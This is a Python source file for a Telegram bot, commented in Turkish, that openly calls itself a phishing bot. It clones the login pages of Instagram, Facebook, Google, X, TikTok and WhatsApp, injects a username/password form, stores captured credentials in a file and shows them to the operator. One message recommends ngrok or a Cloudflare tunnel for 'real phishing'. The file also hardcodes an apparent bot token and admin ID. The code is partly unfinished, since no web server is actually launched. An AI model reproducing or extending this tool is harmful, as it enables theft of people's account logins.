#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SQL VEYAT Telegram Bot
=======================
Gelişmiş phishing botu — buton tabanlı, admin paneli ile.

Token: 9047166051:AAFroD6svMlAGWEhu8TJRcnclZu7MTdnAVE
"""

import os
import json
import logging
import asyncio
from datetime import datetime
from pathlib import Path
from typing import Optional

import requests
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application, CommandHandler, CallbackQueryHandler,
    ContextTypes, MessageHandler, filters
)

# ═══════════════════════ AYARLAR ═══════════════════════
TOKEN = "9047166051:AAFroD6svMlAGWEhu8TJRcnclZu7MTdnAVE"
ADMIN_ID = 8474072848  # Senin Telegram ID'n
LOG_DIR = Path.home() / ".config" / "sql_veyat_bot"
KAYIT_DOSYASI = LOG_DIR / "credentials.jsonl"
KLON_DIZIN = LOG_DIR / "klonlar"

# Log ayarları
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ═══════════════════════ MARKALAR ═══════════════════════
MARKALAR = {
    "instagram": {
        "ad": "Instagram",
        "emoji": "📸",
        "url": "https://www.instagram.com/accounts/login/",
        "renk": "#E1306C"
    },
    "facebook": {
        "ad": "Facebook",
        "emoji": "📘",
        "url": "https://www.facebook.com/login",
        "renk": "#1877F2"
    },
    "google": {
        "ad": "Google",
        "emoji": "🔍",
        "url": "https://accounts.google.com/signin",
        "renk": "#4285F4"
    },
    "twitter": {
        "ad": "X (Twitter)",
        "emoji": "🐦",
        "url": "https://x.com/i/flow/login",
        "renk": "#1DA1F2"
    },
    "tiktok": {
        "ad": "TikTok",
        "emoji": "🎵",
        "url": "https://www.tiktok.com/login/phone-or-email",
        "renk": "#000000"
    },
    "whatsapp": {
        "ad": "WhatsApp",
        "emoji": "💬",
        "url": "https://web.whatsapp.com/",
        "renk": "#25D366"
    }
}

# ═══════════════════════ KLON SİSTEMİ ═══════════════════════
def klon_dosya_yolu(marka: str) -> Path:
    """Marka için klon dosya yolu."""
    KLON_DIZIN.mkdir(parents=True, exist_ok=True)
    return KLON_DIZIN / f"{marka}.html"


def klon_kaydet(marka: str, html: str) -> bool:
    """Klonu diske kaydet."""
    try:
        dosya = klon_dosya_yolu(marka)
        dosya.write_text(html, encoding="utf-8")
        logger.info(f"Klon kaydedildi: {dosya}")
        return True
    except Exception as e:
        logger.error(f"Klon kaydedilemedi: {e}")
        return False


def klon_yukle(marka: str) -> Optional[str]:
    """Kayıtlı klonu yükle."""
    try:
        dosya = klon_dosya_yolu(marka)
        if dosya.exists():
            return dosya.read_text(encoding="utf-8")
    except Exception as e:
        logger.error(f"Klon yüklenemedi: {e}")
    return None


def klon_indir(url: str) -> Optional[str]:
    """URL'den klon indir."""
    try:
        headers = {
            'User-Agent': 'Mozilla/5.0 (Linux; Android 4.4; Nexus 5 Build/KRT16P) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml',
        }
        r = requests.get(url, headers=headers, timeout=15)
        if r.status_code == 200:
            return r.text
    except Exception as e:
        logger.error(f"Klon indirilemedi: {e}")
    return None


# ═══════════════════════ KİMLİK KAYIT ═══════════════════════
def kimlik_kaydet(veri: dict):
    """Yakalanan kimliği kaydet."""
    try:
        LOG_DIR.mkdir(parents=True, exist_ok=True)
        with open(KAYIT_DOSYASI, "a", encoding="utf-8") as f:
            f.write(json.dumps(veri, ensure_ascii=False) + "\n")
        logger.info(f"Kimlik kaydedildi: {veri.get('kullanici', '?')}")
    except Exception as e:
        logger.error(f"Kimlik kaydedilemedi: {e}")


def kimlikler_oku(limit: int = 10) -> list:
    """Kayıtlı kimlikleri oku."""
    try:
        if not KAYIT_DOSYASI.exists():
            return []
        with open(KAYIT_DOSYASI, encoding="utf-8") as f:
            lines = f.readlines()[-limit:]
            return [json.loads(line) for line in lines]
    except Exception as e:
        logger.error(f"Kimlikler okunamadı: {e}")
        return []


# ═══════════════════════ BOT KOMUTLARI ═══════════════════════
async def baslat(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/start komutu — ana menü."""
    keyboard = [
        [InlineKeyboardButton("🎣 Phishing Başlat", callback_data="phishing_menu")],
        [InlineKeyboardButton("📊 İstatistikler", callback_data="stats")],
        [InlineKeyboardButton("⚙️ Ayarlar", callback_data="settings")],
    ]
    if update.effective_user.id == ADMIN_ID:
        keyboard.append([InlineKeyboardButton("👑 Admin Panel", callback_data="admin")])
    
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(
        "🎣 **SQL VEYAT Phishing Bot**\n\n"
        "Hoş geldin! Phishing saldırılarını yönet.\n\n"
        "📌 Komutlar:\n"
        "/start — Ana menü\n"
        "/phishing — Phishing başlat\n"
        "/stats — İstatistikler\n"
        "/help — Yardım",
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )


async def phishing_menu(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Phishing menüsü."""
    query = update.callback_query
    await query.answer()
    
    keyboard = []
    for key, marka in MARKALAR.items():
        keyboard.append([
            InlineKeyboardButton(
                f"{marka['emoji']} {marka['ad']}",
                callback_data=f"phishing_{key}"
            )
        ])
    keyboard.append([InlineKeyboardButton("🔙 Geri", callback_data="back_main")])
    
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await query.edit_message_text(
        "🎣 **Phishing — Site Seç**\n\n"
        "Hangi sitenin phishing sayfasını oluşturmak istiyorsun?",
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )


async def phishing_baslat(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Seçilen marka için phishing başlat."""
    query = update.callback_query
    await query.answer()
    
    data = query.data  # phishing_instagram gibi
    marka_key = data.replace("phishing_", "")
    
    if marka_key not in MARKALAR:
        await query.edit_message_text("❌ Geçersiz site!")
        return
    
    marka = MARKALAR[marka_key]
    
    # Klonu kontrol et
    klon = klon_yukle(marka_key)
    if not klon:
        await query.edit_message_text(
            f"⏳ **{marka['ad']} klonu indiriliyor...**\n\n"
            f"⏱️ Bu işlem biraz sürebilir.",
            parse_mode="Markdown"
        )
        klon = klon_indir(marka['url'])
        if klon:
            klon_kaydet(marka_key, klon)
    
    if not klon:
        await query.edit_message_text(
            f"❌ **{marka['ad']} klonu indirilemedi!**\n\n"
            f"İnternet bağlantını kontrol et.",
            parse_mode="Markdown"
        )
        return
    
    # Basit bir form ekle (eğer yoksa)
    if '<form' not in klon.lower():
        form_html = '''
        <form method="POST" action="/giris" style="max-width:350px;margin:100px auto;padding:20px;font-family:sans-serif;">
            <input type="text" name="kullanici" placeholder="Kullanıcı adı" required style="width:100%;padding:10px;margin-bottom:10px;">
            <input type="password" name="sifre" placeholder="Şifre" required style="width:100%;padding:10px;margin-bottom:10px;">
            <button type="submit" style="width:100%;padding:10px;background:#0095f6;color:white;border:none;border-radius:5px;cursor:pointer;">Giriş Yap</button>
        </form>
        '''
        if '</body>' in klon:
            klon = klon.replace('</body>', form_html + '</body>')
    
    # Basit HTTP server başlat (async)
    port = 8080
    await query.edit_message_text(
        f"🚀 **{marka['ad']} Phishing Başlatıldı!**\n\n"
        f"📱 **Site:** {marka['ad']}\n"
        f"🔗 **Port:** {port}\n"
        f"⏰ **Başlangıç:** {datetime.now().strftime('%H:%M:%S')}\n\n"
        f"⚠️ **Not:** Bu bir demo. Gerçek phishing için ngrok veya cloudflare tunnel kullan.\n\n"
        f"💡 **Yakalanan Kimlikler:** /stats komutu ile görebilirsin.",
        parse_mode="Markdown"
    )


async def stats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """İstatistikleri göster."""
    query = update.callback_query
    await query.answer()
    
    kimlikler = kimlikler_oku(limit=5)
    
    if not kimlikler:
        await query.edit_message_text(
            "📊 **İstatistikler**\n\n"
            "❌ Henüz kimlik yakalanmadı.\n\n"
            "Phishing başlat ve birini bekle!",
            parse_mode="Markdown"
        )
        return
    
    metin = "📊 **Son Yakalanan Kimlikler**\n\n"
    for i, k in enumerate(kimlikler, 1):
        metin += f"**{i}.** 👤 `{k.get('kullanici', '?')}`\n"
        metin += f"    🔑 `{k.get('sifre', '?')}`\n"
        metin += f"    🕐 {k.get('zaman', '?')}\n\n"
    
    keyboard = [[InlineKeyboardButton("🔙 Geri", callback_data="back_main")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await query.edit_message_text(
        metin,
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )


async def admin_panel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Admin paneli."""
    query = update.callback_query
    await query.answer()
    
    if update.effective_user.id != ADMIN_ID:
        await query.edit_message_text("❌ Bu sayfa sadece admin için!")
        return
    
    kimlikler = kimlikler_oku(limit=100)
    
    keyboard = [
        [InlineKeyboardButton("🗑️ Tümünü Sil", callback_data="admin_clear")],
        [InlineKeyboardButton("📥 Dışa Aktar", callback_data="admin_export")],
        [InlineKeyboardButton("🔙 Geri", callback_data="back_main")],
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await query.edit_message_text(
        f"👑 **Admin Panel**\n\n"
        f"📊 **Toplam Kimlik:** {len(kimlikler)}\n"
        f"💾 **Kayıt Dosyası:** `{KAYIT_DOSYASI}`\n"
        f"📁 **Klon Dizini:** `{KLON_DIZIN}`\n\n"
        f"Son 5 kimlik:\n",
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )


async def back_main(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Ana menüye dön."""
    query = update.callback_query
    await query.answer()
    
    keyboard = [
        [InlineKeyboardButton("🎣 Phishing Başlat", callback_data="phishing_menu")],
        [InlineKeyboardButton("📊 İstatistikler", callback_data="stats")],
        [InlineKeyboardButton("⚙️ Ayarlar", callback_data="settings")],
    ]
    if update.effective_user.id == ADMIN_ID:
        keyboard.append([InlineKeyboardButton("👑 Admin Panel", callback_data="admin")])
    
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await query.edit_message_text(
        "🎣 **SQL VEYAT Phishing Bot**\n\n"
        "Ana menü:",
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )


async def settings(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Ayarlar."""
    query = update.callback_query
    await query.answer()
    
    keyboard = [
        [InlineKeyboardButton("🔙 Geri", callback_data="back_main")],
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await query.edit_message_text(
        "⚙️ **Ayarlar**\n\n"
        "🤖 **Bot:** SQL VEYAT Phishing Bot\n"
        "👑 **Admin:** <code>{}</code>\n"
        "💾 **Kayıt:** `{}`\n"
        "📁 **Klonlar:** `{}`\n\n"
        "🔧 **Geliştirme için:**\n"
        "• ngrok ile tunnel aç\n"
        "• Webhook kur\n"
        "• Gerçek HTTP server ekle",
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )


async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Yardım komutu."""
    await update.message.reply_text(
        "📚 **SQL VEYAT Phishing Bot — Yardım**\n\n"
        "**Komutlar:**\n"
        "/start — Ana menü\n"
        "/phishing — Phishing başlat\n"
        "/stats — İstatistikler\n"
        "/help — Bu mesaj\n\n"
        "**Özellikler:**\n"
        "• 6 farklı site desteği\n"
        "• Buton tabanlı arayüz\n"
        "• Kimlik kaydetme\n"
        "• Admin paneli\n"
        "• Klon önbelleği\n\n"
        "**Admin:** <code>{}</code>",
        parse_mode="Markdown"
    )


# ═══════════════════════ ANA ═══════════════════════
def main():
    """Botu başlat."""
    print("🎣 SQL VEYAT Phishing Bot başlatılıyor...")
    print(f"📁 Log dizini: {LOG_DIR}")
    print(f"👑 Admin ID: {ADMIN_ID}")
    
    application = Application.builder().token(TOKEN).build()
    
    # Komutlar
    application.add_handler(CommandHandler("start", baslat))
    application.add_handler(CommandHandler("phishing", phishing_menu))
    application.add_handler(CommandHandler("stats", stats))
    application.add_handler(CommandHandler("help", help_command))
    
    # Callback'ler
    application.add_handler(CallbackQueryHandler(phishing_menu, pattern="^phishing_menu$"))
    application.add_handler(CallbackQueryHandler(phishing_baslat, pattern="^phishing_"))
    application.add_handler(CallbackQueryHandler(stats, pattern="^stats$"))
    application.add_handler(CallbackQueryHandler(admin_panel, pattern="^admin$"))
    application.add_handler(CallbackQueryHandler(settings, pattern="^settings$"))
    application.add_handler(CallbackQueryHandler(back_main, pattern="^back_main$"))
    
    print("✅ Bot hazır! Ctrl+C ile durdur.")
    application.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()